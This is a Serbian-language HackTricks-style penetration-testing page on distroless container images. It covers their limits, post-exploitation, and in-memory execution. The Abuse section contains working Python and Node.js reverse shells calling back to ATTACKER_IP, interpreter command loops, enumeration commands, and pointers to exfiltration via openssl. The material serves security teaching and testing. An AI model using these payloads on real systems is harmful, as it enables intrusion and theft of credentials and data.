# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless kontejneri

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

**Distroless** slika kontejnera sadrži **minimalne komponente za izvršavanje potrebne za pokretanje jedne konkretne aplikacije**, a namerno uklanja uobičajene alate distribucije, kao što su upravljači paketima, školjke i veliki skupovi generičkih uslužnih programa korisničkog prostora. U praksi, distroless slike često sadrže samo izvršnu datoteku aplikacije ili okruženje za izvršavanje, njene deljene biblioteke, skupove sertifikata i veoma jednostavnu strukturu sistema datoteka. <sup>[[1]](#references)</sup>

Poenta nije u tome da je distroless novi primitiv za izolaciju na nivou jezgra. Distroless je **strategija dizajna slike**. Menja ono što je dostupno **unutar** sistema datoteka kontejnera, a ne način na koji jezgro izoluje kontejner. Ova razlika je važna jer distroless ojačava okruženje prvenstveno smanjenjem onoga što napadač može da iskoristi nakon što dobije mogućnost izvršavanja koda. Ne zamenjuje imenske prostore, seccomp, mogućnosti, AppArmor, SELinux niti bilo koji drugi mehanizam izolacije tokom izvršavanja.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Zašto postoji distroless

Distroless slike se prvenstveno koriste za smanjenje:

- veličine slike
- operativne složenosti slike
- broja paketa i izvršnih datoteka koje mogu da sadrže ranjivosti
- broja alata dostupnih napadaču nakon kompromitovanja sistema

Zato su distroless slike popularne za produkciono postavljanje aplikacija. Kontejner koji ne sadrži školjku, upravljač paketima i gotovo nikakve generičke alate obično je lakše operativno procenjivati, a teže ga je zloupotrebiti interaktivno nakon kompromitovanja.

Primeri poznatih porodica slika u distroless stilu uključuju:

- Google distroless slike <sup>[[1]](#references)</sup>
- Chainguard ojačane/minimalne slike <sup>[[2]](#references)</sup>

Proverite tačnu oznaku slike kada utvrđujete da li radno opterećenje ima školjku. [Google Distroless debug slike](https://github.com/GoogleContainerTools/distroless#debug-images), uključujući varijante `:debug` i `:debug-nonroot`, sadrže BusyBox školjku. Te varijante koristite za otklanjanje problema, a za produkciona radna opterećenja koja treba da rade bez školjke izaberite odgovarajuću sliku koja nije namenjena za otklanjanje grešaka.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Šta distroless ne znači

Distroless kontejner **nije**:

- automatski bez root privilegija
- automatski bez privilegija
- аутоматски само за читање
- аутоматски заштићено помоћу seccomp-а, AppArmor-а или SELinux-а
- аутоматски безбедно од бекства из контејнера

И даље је могуће покренути distroless слику са `--privileged`, дељењем простора имена хоста, опасним bind монтирањима или монтираним прикључком за извршно окружење. У том случају, слика може бити минимална, али контејнер и даље може бити катастрофално небезбедан. Distroless мења **површину напада у корисничком простору**, а не **границу поверења у језгро**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Типичне оперативне карактеристике

Када компромитујете distroless контејнер, прво што обично приметите јесте да уобичајене претпоставке више не важе. Можда нема `sh`, нема `bash`, нема `ls`, нема `id`, нема `cat`, а понекад чак ни окружења заснованог на libc-у које функционише онако како очекују ваше уобичајене технике. То утиче и на нападе и на одбрану, јер недостатак алата мења отклањање грешака, реаговање на инциденте и активности након експлоатације.

Најчешћи обрасци су:

- извршно окружење апликације постоји, али готово ничег другог нема
- корисни терети засновани на љусци не успевају јер љуска не постоји
- уобичајене једнолинијске команде за пописивање не успевају јер недостају помоћни програми
- често су присутне и заштите система датотека, као што су коренски систем датотека само за читање или `noexec` на уписивим tmpfs локацијама

Та комбинација је оно због чега људи обично говоре о „наоружавању distroless окружења“.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless и активности након експлоатације

Главни изазов за нападача у distroless окружењу није увек почетно удаљено извршавање кода. Често је важније оно што следи. Ако компромитовано радно оптерећење омогућава извршавање кода у језичком извршном окружењу, као што су Python, Node.js, Java или Go, можда ћете моћи да извршавате произвољну логику, али не кроз уобичајене токове рада усредсређене на љуску, који су чести код других Linux мета.

То значи да се активности након експлоатације често усмеравају у једном од три правца:

1. **Користите постојеће језичко извршно окружење директно** за пописивање окружења, отварање сокета, читање датотека или смештање додатних корисних терета.
2. **Учитајте сопствене алате у меморију** ако је систем датотека само за читање или су уписиве локације монтиране са опцијом `noexec`.
3. **Злоупотребите постојеће бинарне датотеке у слици** ако апликација или њене зависности садрже нешто неочекивано корисно.

## <span class="translation-source-anchor" id="abuse"></span>Злоупотреба

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Nabrojte izvršno okruženje koje već imate

U mnogim distroless kontejnerima nema ljuske, ali postoji izvršno okruženje aplikacije. Ako je cilj Python servis, Python je dostupan. Ako je cilj Node.js, Node je dostupan. To često pruža dovoljno funkcionalnosti za nabrajanje datoteka, čitanje promenljivih okruženja, otvaranje obrnutih ljuski i pripremu izvršavanja u memoriji, a da se pritom nikada ne pozove `/bin/sh`.

Jednostavan primer u Pythonu:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Jednostavan primer u Node.js-u:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- oporavak promenljivih okruženja, često uključujući akreditive ili krajnje tačke servisa
- nabrajanje sistema datoteka bez `/bin/ls`
- pronalaženje putanja u koje može da se upisuje i montiranih tajni

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Interaktivno izvršno okruženje bez `/bin/sh`

Ako slika ne sadrži `sh` ili `bash`, klasična obrnuta ljuska zasnovana na ljusci neće raditi. U tom slučaju, izložite interaktivnu sesiju u instaliranom jezičkom izvršnom okruženju umesto da pokrećete nepostojeću ljusku.

Na primer, ovaj Python sadržaj preusmerava interaktivnu Python konzolu preko soketa:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Odgovarajući pristup u Node.js-u može da izvršava JavaScript primljen preko soketa. To je JavaScript REPL, a ne ljuska operativnog sistema; operacije nad sistemom datoteka, procesima i mrežom moraju se obavljati pomoću Node API-ja:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Oba primera zahtevaju odlaznu mrežnu vezu i dostupan interpreter, a oba pružaju samo funkcionalnosti koje taj interpreter izlaže.

Ako slika neočekivano sadrži `/bin/sh`, klasični sadržaji za ljusku uz pomoć interpretera i dalje su korisni. Prikazani su odvojeno jer nisu zaista bez ljuske:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Stariji obrazac Python komandne petlje takođe je koristan kada `/bin/sh` postoji, ali je interaktivni PTY nepraktičan. Ovde je zadržan uz jasno navođenje stvarne zavisnosti: `subprocess.run(..., shell=True)` poziva sistemsku ljusku i zato **nije** tehnika bez ljuske.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Potpun primer: Python komandna petlja bez ljuske

Ako slika sadrži Python, ali uopšte nema ljusku, lokalni Python REPL i dalje može da podrži pregled sistema datoteka, okruženja i mreže:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Ova petlja ne poziva `/bin/sh`. Ona direktno izvršava Python izraze i naredbe, pa se za operacije moraju koristiti Python API-ji umesto komandi ljuske. U okviru tog ograničenja, i dalje može da pruži velik deo mogućnosti osnovne ljuske: nabrajanje sistema datoteka i okruženja, pristup podacima, mrežne aktivnosti i pripremu dodatnih sadržaja kroz instalirano izvršno okruženje.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Izvršavanje alata u memoriji

Distroless slike se često kombinuju sa:

- `readOnlyRootFilesystem: true`
- tmpfs-om u koji može da se upisuje, ali ima `noexec`, kao što je `/dev/shm`
- nedostatkom alata za upravljanje paketima

Та комбинација чини класичне токове рада типа „преузми бинарну датотеку на диск и покрени је“ непоузданим. У тим случајевима, технике извршавања у меморији постају главно решење.

Наменска страница о томе је:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Најрелевантније технике тамо су:

- `memfd_create` + `execve` преко скриптних окружења <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

За сервис написан у Python-у, Node.js-у или PHP-у, улазна тачка може бити рањивост у апликацији, попут убацивања шаблона, загађивања прототипа или небезбедног извршавања кода. Ако то омогући извршавање кода унутар процеса, техника `/proc/self/mem` може да покрене учитавач без љуске или извршне датотеке на диску. Извршавање се и даље одвија под идентитетом процеса контејнера; за излазак из контејнера потребна је посебна слабост у окружењу за извршавање или на граници хоста. За предуслове погледајте [технике за системе само за читање, са noexec-ом и distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md).

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Постојећи бинарни фајлови већ у слици

Неке distroless слике и даље садрже бинарне фајлове неопходне за рад, који постају корисни након компромитовања. Често уочен пример је `openssl`, јер је апликацијама понекад потребан за криптографске задатке или задатке повезане са TLS-ом.

Једноставан образац за претрагу је:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Ако је `openssl` присутан, може се користити за:

- одлазне TLS везе
- изношење података преко дозвољеног излазног канала
- припрему података корисног терета у виду кодираних/шифрованих блокова

Конкретна злоупотреба зависи од тога шта је заиста инсталирано, али општа идеја је да distroless не значи „уопште нема алата“, већ „знатно мање алата него у слици уобичајене дистрибуције“.

## <span class="translation-source-anchor" id="checks"></span>Provere

Циљ ових провера је да се утврди да ли је слика заиста distroless у пракси и који су окружење за извршавање или помоћни бинарни фајлови и даље доступни након експлоатације.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Šta je ovde zanimljivo:

- Ако нема љуске, али је доступно окружење за извршавање као што су Python или Node, након експлоатације треба прећи на извршавање посредством окружења за извршавање.
- Ако је коренски систем датотека само за читање, а `/dev/shm` је уписив, али са `noexec`, технике извршавања у меморији постају много релевантније.
- Ako postoje pomoćni binarni programi kao što su `openssl`, `busybox` ili `java`, oni mogu ponuditi dovoljno funkcionalnosti za uspostavljanje daljeg pristupa.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Podrazumevane postavke okruženja izvršavanja

| Stil slike / platforme | Podrazumevano stanje | Tipično ponašanje | Често ручно ублажавање |
| --- | --- | --- | --- |
| Google slike u distroless stilu | Minimalni korisnički prostor po dizajnu | Bez ljuske, bez upravljača paketima, samo zavisnosti aplikacije i okruženja za izvršavanje | dodavanje slojeva za otklanjanje grešaka, bočnih kontejnera sa ljuskama, kopiranje busybox-a ili alata |
| Chainguard minimalne slike | Minimalni korisnički prostor po dizajnu | Smanjen skup paketa, često usmeren na jedno okruženje za izvršavanje ili jednu uslugu | korišćenje `:latest-dev` ili varijanti za otklanjanje grešaka, kopiranje alata tokom izgradnje |
| Kubernetes radna opterećenja koja koriste distroless slike | Zavisi od konfiguracije Poda | Distroless utiče samo na korisnički prostor; bezbednosni položaj Poda i dalje zavisi od specifikacije Poda i podrazumevanih postavki okruženja za izvršavanje | dodavanje privremenih kontejnera za otklanjanje grešaka, montiranja hosta, privilegovanih postavki Poda |
| Docker / Podman koji pokreću distroless slike | Zavisi od zastavica pri pokretanju | Minimalni sistem datoteka, ali bezbednost okruženja za izvršavanje i dalje zavisi od zastavica i konfiguracije demona | `--privileged`, deljenje imenskih prostora hosta, montiranje soketa okruženja za izvršavanje, upisiva povezivanja sa hostom |

Ključna stvar je da je distroless **svojstvo slike**, a ne zaštita tokom izvršavanja. Njegova vrednost proizlazi iz smanjenja onoga što je dostupno unutar sistema datoteka nakon kompromitovanja. Višefazne izgradnje su uobičajen način da se alati za izgradnju izostave iz konačne slike. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Povezane stranice

Za zaobilaženja provera sistema datoteka i izvršavanja iz memorije koja su često potrebna u distroless okruženjima:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Za zloupotrebe okruženja za izvršavanje kontejnera, soketa i tačaka montiranja koje se i dalje odnose na distroless radna opterećenja:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [GoogleContainerTools — Distroless slike kontejnera](https://github.com/GoogleContainerTools/distroless)
- [2] [Dokumentacija za Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` — stranica priručnika za Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
